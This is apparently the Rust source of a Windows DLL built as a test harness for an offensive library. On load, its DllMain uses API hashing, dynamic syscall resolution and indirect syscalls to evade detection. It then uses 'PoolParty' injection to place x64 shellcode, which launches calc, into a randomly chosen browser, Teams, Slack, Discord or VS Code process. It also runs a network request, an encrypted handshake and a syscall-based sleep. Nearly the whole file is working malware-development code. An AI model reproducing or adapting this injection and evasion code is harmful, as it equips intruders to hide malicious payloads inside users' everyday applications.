#![allow(non_snake_case)]

use zada_xor::cipher::communication::SecureDataPacket;
use zada_xor::cipher::handshake::*;
use zada_xor::cipher::keys::Identity;
use zada_xor::net::net_req_and_response::net_req_and_response;
use zada_xor::nt::loader::ldr_load_dll::*;
use zada_xor::nt::types::*;
use zada_xor::techniques::discovery::process::*;
use zada_xor::techniques::evasion::api_hashing::*;
use zada_xor::techniques::evasion::dinamic_api_resolution::*;
use zada_xor::techniques::evasion::execution::dinamic_ssn::*;
use zada_xor::techniques::evasion::execution::indirect_syscall::*;
use zada_xor::techniques::evasion::process_inyection::poolparty_inyect_random_process::*;
use zada_xor::unicode_string;

use core::ffi::c_void;

const DLL_PROCESS_DETACH: u32 = 0;
const DLL_PROCESS_ATTACH: u32 = 1;
const DLL_THREAD_ATTACH: u32 = 2;
const DLL_THREAD_DETACH: u32 = 3;

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(
    _hinst_dll: *mut c_void,
    fdw_reason: u32,
    _lpv_reserved: *mut c_void,
) -> i32 {
    match fdw_reason {
        DLL_PROCESS_ATTACH => {
            let dll_name_ole32 = unicode_string!("ole32.dll");
            let mut ole32_handle: HANDLE = std::ptr::null_mut();

            match ldr_load_dll(
                0 as PCWSTR,
                0 as PULONG,
                &dll_name_ole32,
                &mut ole32_handle as PHANDLE,
            ) {
                Ok(h) => h,
                Err(e) => {
                    println!("Error al cargar la DLL: {}", e);
                    return 0;
                }
            };

            // match co_initialize_ex(){
            //   Initialized =>
            //};

            //msedge.exe, chrome.exe, firefox.exe, Teams.exe, Slack.exe, Discord.exe, Code.exe

            let hashed_process_names = vec![
                0xe62d4207, 0x12fcf148, 0xcab1b513, 0x3a473660, 0xb7f73985, 0x9ca920d1, 0xe68c7ba9,
            ];

            let bytes_to_write: &[u8] = &[
                0x50, 0x51, 0x52, 0x53, 0x56, 0x57, 0x55, 0x6A, 0x60, 0x5A, 0x68, 0x63, 0x61, 0x6C,
                0x63, 0x54, 0x59, 0x48, 0x83, 0xEC, 0x28, 0x65, 0x48, 0x8B, 0x32, 0x48, 0x8B, 0x76,
                0x18, 0x48, 0x8B, 0x76, 0x10, 0x48, 0xAD, 0x48, 0x8B, 0x30, 0x48, 0x8B, 0x7E, 0x30,
                0x03, 0x57, 0x3C, 0x8B, 0x5C, 0x17, 0x28, 0x8B, 0x74, 0x1F, 0x20, 0x48, 0x01, 0xFE,
                0x8B, 0x54, 0x1F, 0x24, 0x0F, 0xB7, 0x2C, 0x17, 0x8D, 0x52, 0x02, 0xAD, 0x81, 0x3C,
                0x07, 0x57, 0x69, 0x6E, 0x45, 0x75, 0xEF, 0x8B, 0x74, 0x1F, 0x1C, 0x48, 0x01, 0xFE,
                0x8B, 0x34, 0xAE, 0x48, 0x01, 0xF7, 0x6A, 0x01, 0x5A, 0xFF, 0xD7, 0x48, 0x83, 0xC4,
                0x30, 0x5D, 0x5F, 0x5E, 0x5B, 0x5A, 0x59, 0x58, 0xC3,
            ];
            match poolparty_inyect_random_process(hashed_process_names, bytes_to_write) {
                Ok(_) => {}
                Err(e) => {}
            };

            let dll_name = unicode_string!("WinHttp.dll");
            let mut winhttp_handle: HANDLE = std::ptr::null_mut();

            match ldr_load_dll(
                0 as PCWSTR,
                0 as PULONG,
                &dll_name,
                &mut winhttp_handle as PHANDLE,
            ) {
                Ok(h) => h,
                Err(e) => {
                    return 0;
                }
            };

            match net_req_and_response("www.google.com", "/", "Mozilla/5.0", "GET", None, None) {
                Ok(data) => {
                    let preview = String::from_utf8_lossy(&data[..data.len().min(100)]);
                }
                Err(e) => println!("[-] net_req_and_response error: {}", e),
            }

            match get_process_table() {
                Ok(table) => {}
                Err(e) => println!("Error al ejecu8784tar la syscall: {}", e),
            };

            let ntdll_base_addr =
                unsafe { get_ntdll_base().expect("Failed to get ntdll.dll base address") };

            let identity_server = Identity::new();
            let identity_client = Identity::new();

            let (client_handshake_packet, simetric_key_for_client) =
                SecureClientHandshakePacket::new(
                    identity_server.public_key.to_bytes(),
                    identity_client.public_key.to_bytes(),
                );

            let mut buffer_dinamico = String::with_capacity(32);
            buffer_dinamico.push_str("RustInternals123");

            let (symmetric_key_for_server, _trash_pub_key_server) =
                match client_handshake_packet.process_packet(&identity_server.private_key) {
                    Ok((symmetric_key, pub_key)) => (symmetric_key, pub_key),
                    Err(e) => {
                        println!("Error: {}", e);
                        return 0;
                    }
                };

            let data = SecureDataPacket::cipher(
                "Hola esto es un mensaje que va a ir cifrado".as_bytes(),
                &simetric_key_for_client,
            );

            let mut data_alterado = data.payload;
            data_alterado[0] = 0;

            let segundos = 60;
            let mut delay_interval: i64 = -(segundos * 10_000_000);

            let ssn_code = match get_dinamic_ssn(unique_hash("NtDelayExecution")) {
                Ok(ssn) => ssn,
                Err(e) => panic!("Error al obtener el SSN: {}", e),
            };

            unsafe {
                let status = indirect_syscall_6(
                    unique_hash("NtDelayExecution"),
                    ssn_code,
                    0,
                    &mut delay_interval as *mut i64 as usize,
                    0,
                    0,
                    0,
                    0,
                    0,
                    0,
                );

                match status {
                    Ok(0) => println!("bien"),
                    Ok(val) => println!("mal, status: 0x{:X}", val),
                    Err(err) => println!("Error al ejecutar la syscall: {}", err),
                }
            }
        }
        DLL_THREAD_ATTACH => {}
        DLL_THREAD_DETACH => {}
        DLL_PROCESS_DETACH => {
        }
        _ => {}
    }

    1 
}

